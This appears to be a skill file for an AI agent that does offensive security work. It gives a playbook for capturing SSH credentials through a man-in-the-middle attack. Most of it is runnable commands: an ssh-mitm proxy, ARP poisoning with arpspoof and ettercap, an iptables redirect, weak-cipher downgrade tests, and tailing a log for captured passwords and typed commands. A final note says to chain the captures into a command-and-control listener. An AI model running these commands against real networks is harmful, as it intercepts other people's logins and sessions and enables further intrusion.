---
name: ssh-mitm
description: "Invoke this skill when SSH weak algorithm negotiation (CVE-2015-4401, CVE-2023-48795 Terrapin) is found. Performs MITM credential capture via arpspoof + ettercap + ssh-mitm. Requires LAN access or use ettercap on same subnet."
---

# ssh-mitm: SSH credential capture via MITM

## When to use

- Found CVE-2015-4401 (weak SSH algorithms: diffie-hellman-group1-sha1, 3des-cbc, hmac-md5)
- Found CVE-2023-48795 Terrapin (OpenSSH < 9.6, ChaCha20-Poly1305 / CBC-EtM)
- SSH port open and target on reachable subnet

## Tool: ssh-mitm (automated MITM proxy)

```bash
# Install (if needed)
pip install ssh-mitm --break-system-packages 2>/dev/null

# Start MITM SSH proxy — intercepts credentials
# Replace LHOST with artex container IP, TARGET_IP with victim
ssh-mitm server \
  --remote-host <TARGET_IP> \
  --listen-port 2222 \
  --log-level info &

echo "[*] SSH MITM proxy on :2222 → <TARGET_IP>:22"
echo "[*] Waiting for connections... redirect victim traffic to :2222"
```

## ARP poisoning to redirect traffic (LAN only)

```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Start arp poisoning (victim → gateway spoofing)
arpspoof -i eth0 -t <VICTIM_IP> <GATEWAY_IP> &
arpspoof -i eth0 -t <GATEWAY_IP> <VICTIM_IP> &

# Redirect SSH traffic to our proxy
iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222
```

## Ettercap MITM (alternative)

```bash
# ARP MITM with ettercap
ettercap -T -q -M arp:remote /<VICTIM_IP>// /<GATEWAY_IP>// &

# Or use ettercap filter to downgrade to weak cipher
# ettercap -T -q -F ssh_downgrade.ef -M arp /<VICTIM>// /<GW>//
```

## Terrapin PoC (CVE-2023-48795)

```bash
# Verify Terrapin vulnerability
nuclei -t /opt/nuclei-templates/http/cves/2023/CVE-2023-48795.yaml \
  -u <TARGET_IP>:22 -silent

# Manual check with nmap
nmap -sV --script ssh2-enum-algos -p 22 <TARGET_IP>

# ssh-mitm handles Terrapin automatically when targeting vulnerable servers
ssh-mitm server --remote-host <TARGET_IP> --listen-port 2222 \
  --transparent 2>&1 | grep -E "credential|password|login"
```

## Weak algorithm downgrade attack

```bash
# Force SSH client to use weak algorithms (test from attacker)
ssh -oKexAlgorithms=+diffie-hellman-group1-sha1 \
    -oCiphers=+3des-cbc \
    -oMACs=+hmac-md5 \
    -p 22 user@<TARGET_IP>

# Check if server accepts forced weak negotiation
ssh-audit -p 22 <TARGET_IP> 2>&1 | grep -E "warn|fail|crit"
```

## Capture & report

```bash
# Monitor ssh-mitm for captured credentials
# Look for lines like: [INFO] Credentials: user:password@host
tail -f /tmp/ssh-mitm.log | grep -E "credential|password|publickey"
```

## Notes

- ARP MITM requires being on the same L2 subnet as target
- ssh-mitm can capture passwords AND session content (commands typed)
- Terrapin (CVE-2023-48795) allows message injection but NOT direct credential theft
- Always start MTLS listener before capturing to chain into C2
